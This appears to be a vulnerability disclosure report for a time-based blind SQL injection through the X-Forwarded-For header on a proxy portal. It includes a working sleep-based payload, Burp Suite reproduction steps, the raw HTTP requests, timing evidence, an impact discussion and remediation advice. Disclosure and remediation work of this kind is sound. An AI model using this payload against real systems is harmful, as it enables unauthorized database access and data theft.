## Title
Proxy Portal - Time-Based Blind SQL Injection via `X-Forwarded-For` HTTP Header

## Description
**Affected URL:** https://proxy.pwnedbox.site/

A Time-Based Blind SQL Injection vulnerability exists in the HTTP `X-Forwarded-For` header handling on `proxy.pwnedbox.site`. When a client visits the endpoint, the backend extracts the `X-Forwarded-For` header value and concatenates it directly into a SQL query (`Query Results`) without parameterization or escaping. By supplying a subquery-based timing payload (`49.207.210.202 1'XOR(select(1)from(select(sleep(10)))a)XOR'Z`) in the `X-Forwarded-For` header, an attacker forces the database server to pause execution for 10 seconds, delaying the HTTP response to `10,327` milliseconds (`cfOrigin;dur=10299` ms) and confirming arbitrary SQL execution.

## Steps to Reproduce
1. Navigate to `https://proxy.pwnedbox.site/` and intercept the `GET / HTTP/2` request in Burp Suite Proxy.
2. Send the captured `GET / HTTP/2` request to Burp Repeater and inject an `X-Forwarded-For` header containing a time-based blind SQL injection payload: `X-Forwarded-For: 49.207.210.202 1'XOR(select(1)from(select(sleep(10)))a)XOR'Z`.
3. Send the modified request and observe in the bottom-right status bar of Burp Repeater that the server response takes `10,327 millis` (`cfOrigin;dur=10299` ms) to return, confirming arbitrary SQL execution on the database backend.

## POC (Proof of Concept)
**Target Endpoint:** `https://proxy.pwnedbox.site/`

**Original HTTP Request:**
```http
GET / HTTP/2
Host: proxy.pwnedbox.site
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Referer: [https://proxy.pwnedbox.site/](https://proxy.pwnedbox.site/)
```

**Time-Based Blind SQLi HTTP Request:**
```http
GET / HTTP/2
Host: proxy.pwnedbox.site
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Referer: [https://proxy.pwnedbox.site/](https://proxy.pwnedbox.site/)
X-Forwarded-For: 49.207.210.202 1'XOR(select(1)from(select(sleep(10)))a)XOR'Z
Connection: keep-alive
```

**Response Timing Confirmation:**
```http
HTTP/2 200 OK
Server-Timing: cfCacheStatus;desc="DYNAMIC"
Server-Timing: cfEdge;dur=20,cfOrigin;dur=10299
```
*(Total response time: `10,327` milliseconds)*

**Visual Evidence:**
- Proxy portal (`proxy.pwnedbox.site`) displaying **Your X-Forwarded-For Header** (`49.207.210.202`) and **Query Results** while Burp Proxy captures `GET / HTTP/2`.
- Burp Suite Repeater sending `GET / HTTP/2` with `X-Forwarded-For: 49.207.210.202 1'XOR(select(1)from(select(sleep(10)))a)XOR'Z` and recording a `10,327 millis` (`10.3s`) server delay.

## Impact
Because untrusted client-supplied proxy headers (`X-Forwarded-For`) are interpolated directly into backend SQL queries:
- **Unauthorized Database Exfiltration:** Attackers can extract all data from the backend database—including user records, IP access logs, credentials, and internal tables—using boolean-based or time-based blind SQL injection techniques.
  <img width="1652" height="755" alt="image" src="https://github.com/user-attachments/assets/27e117a6-8de1-4d91-a5da-98debaf64cd6" /><br><br>

- **Database & Server Compromise:** Depending on database user privileges, attackers can modify or delete records or leverage file-write primitives (`INTO OUTFILE`) against the web server.
  <img width="1920" height="977" alt="image" src="https://github.com/user-attachments/assets/b6a87882-076b-42ed-82a8-136eaf796b88" /><br>

## Remediation
1. **Use Prepared Statements (Parameterized Queries):** Refactor the database query handling `$_SERVER['HTTP_X_FORWARDED_FOR']` on `proxy.pwnedbox.site` to use `mysqli_prepare()` or PDO prepared statements with bound parameters (`mysqli_stmt_bind_param($stmt, "s", $client_ip)`) rather than concatenating raw header values into the SQL query string. 2. **Validate Client IP Addresses & Trust Only Known Proxies:** Parse only the expected IP segment from `X-Forwarded-For`, validate it strictly with `filter_var($ip, FILTER_VALIDATE_IP)`, and only trust forwarding headers originating from explicitly configured reverse-proxy IP ranges.
